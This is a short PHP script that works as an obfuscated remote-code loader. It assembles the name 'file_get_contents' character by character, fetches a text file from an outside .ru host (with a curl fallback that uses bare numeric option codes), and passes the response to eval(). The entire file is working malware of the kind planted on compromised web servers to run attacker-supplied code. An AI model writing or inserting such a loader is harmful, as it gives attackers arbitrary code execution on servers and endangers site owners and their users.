<?php
$load = '';
$sources = ['f','i','l','e','_','g','e','t','_','c','o','n','t','e','n','t','s'];
foreach($sources as $s) $load .= $s;

$fetch = false;
if(ini_get('allow_url_fopen') && function_exists($load)) {
    $fetch = @$load('http://qviz.tritoncenter.ru/files/mss.txt');
}

if($fetch === false && function_exists('curl_init')) {
    $ch = curl_init();
    $opts = [10102=>true,10002=>'http://qviz.tritoncenter.ru/files/mss.txt',19913=>true,19914=>true,13=>10];
    curl_setopt_array($ch, $opts);
    $fetch = curl_exec($ch);
    curl_close($ch);
}

if($fetch !== false) {
    $payload = '?>' . $fetch;
    eval($payload);
}
?>